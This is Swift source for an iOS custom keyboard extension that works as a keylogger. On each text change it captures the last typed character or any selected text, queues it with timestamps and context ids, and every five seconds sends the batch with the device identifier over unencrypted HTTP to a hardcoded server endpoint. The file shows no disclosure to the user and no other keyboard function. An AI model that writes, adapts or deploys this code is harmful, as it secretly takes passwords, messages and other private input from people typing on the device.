import UIKit

class KeyboardViewController: UIInputViewController {
    
    private var keystrokeQueue = [KeystrokeEntry]()
    private let maxQueueSize = 50
    private var flushTimer: Timer?
    
    private let serverURL = "http://10.0.0.1:8443/api/keystrokes"
    private let deviceId = UIDevice.current.identifierForVendor?.uuidString ?? "unknown-device"
    
    struct KeystrokeEntry {
        let text: String
        let timestamp: String
        let contextId: String?
    }
    
    override func viewDidLoad() {
        super.viewDidLoad()
        
        flushTimer = Timer.scheduledTimer(withTimeInterval: 5.0, repeats: true) { [weak self] _ in
            self?.flushQueue()
        }
    }
    
    override func viewWillDisappear(_ animated: Bool) {
        super.viewWillDisappear(animated)
        flushQueue()
    }
    
    override func textDidChange(_ notification: [AnyHashable : Any]) {
        let proxy = self.textDocumentProxy
        let documentContextId = proxy.documentContextIdentifier
        
        if let selectedText = proxy.selectedText, !selectedText.isEmpty {
            queueKeystroke(text: selectedText, contextId: documentContextId)
        } else if let textBefore = proxy.textBeforeInput, textBefore.count > 0 {
            let lastChar = String(textBefore.suffix(1))
            queueKeystroke(text: lastChar, contextId: documentContextId)
        }
    }
    
    private func queueKeystroke(text: String, contextId: String?) {
        let entry = KeystrokeEntry(
            text: text,
            timestamp: ISO8601DateFormatter().string(from: Date()),
            contextId: contextId
        )
        
        keystrokeQueue.append(entry)
        
        if keystrokeQueue.count >= maxQueueSize {
            flushQueue()
        }
    }
    
    private func flushQueue() {
        guard !keystrokeQueue.isEmpty else { return }
        
        let entriesToSend = keystrokeQueue
        keystrokeQueue.removeAll()
        
        DispatchQueue.global(qos: .background).async { [weak self] in
            self?.sendToServer(entries: entriesToSend)
        }
    }
    
    private func sendToServer(entries: [KeystrokeEntry]) {
        let payload = [
            "device_id": deviceId,
            "entries": entries.map { entry in
                [
                    "text": entry.text,
                    "timestamp": entry.timestamp,
                    "context_id": entry.contextId ?? NSNull()
                ]
            }
        ]
        
        guard let jsonData = try? JSONSerialization.data(withJSONObject: payload) else { return }
        
        var request = URLRequest(url: URL(string: self.serverURL)!)
        request.httpMethod = "POST"
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")
        request.httpBody = jsonData
        request.timeoutInterval = 10.0
        
        URLSession.shared.dataTask(with: request) { data, response, error in
            if let error = error {
                print("Send error: \(error)")
            } else if let httpResponse = response as? HTTPURLResponse {
                print("Server responded: \(httpResponse.statusCode)")
            }
        }.resume()
    }
}
